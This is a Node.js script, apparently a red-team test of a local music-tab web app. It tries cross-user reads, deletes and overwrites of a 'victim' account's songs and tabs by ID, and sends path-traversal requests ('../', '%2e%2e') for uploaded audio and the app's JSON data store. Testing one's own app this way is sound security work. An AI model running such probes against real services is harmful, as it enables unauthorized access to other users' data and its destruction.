import fs from 'node:fs';
import { Client } from './lib.mjs';
const v=new Client(); await v.register(`victim_${Date.now()}@example.com`,'Senha!Forte123');
const wav=fs.readFileSync('/tmp/redteam-browser/guitar_repeated_E4.wav');
let r=await v.req('POST','/api/music/convert',{title:'victim',instrument:'guitar',mediaBase64:wav.toString('base64'),mediaFilename:'v.wav',notes:[{timestamp:0,midi:64,duration:0.4,clarity:0.9}],durationSeconds:2,bpm:100});
console.log('victim convert', r.status, r.json?.song?.audioUrl);
const sid=r.json.song.id, tid=r.json.tab.id;
r=await v.req('GET','/api/media/audio/'+sid); console.log('victim own audio', r.status);
const d=new Client(); await d.login('demo@ontabs.local','1234');
for (const p of ['/api/media/audio/'+sid, '/api/media/audio/'+sid+'.wav', '/api/media/audio/'+encodeURIComponent(sid), '/api/media/audio/%20'+sid, '/api/songs/'+sid, '/api/tabs/'+tid, '/api/songs/'+tid]) { r=await d.req('GET',p); console.log('demo', p, r.status); }
r=await d.req('DELETE','/api/songs/'+sid); console.log('demo delete victim', r.status);
r=await d.req('POST','/api/tabs',{id:tid,title:'pwn',notes:[]}); console.log('demo overwrite victim tab', r.status);
for (const p of ['/uploads/audio/'+sid+'.wav','/data/ontabs-store.json','/../uploads/audio/'+sid+'.wav','/%2e%2e/uploads/audio/'+sid+'.wav','/assets/../../uploads/audio/'+sid+'.wav']) { const x=await fetch('http://127.0.0.1:3291'+p); const t=await x.text(); console.log('static', p, x.status, x.headers.get('content-type'), t.slice(0,15).replace(/\s/g,' ')); }
r=await v.req('GET','/api/songs/'+sid); console.log('victim still has song', r.status, r.json?.tab?.title);
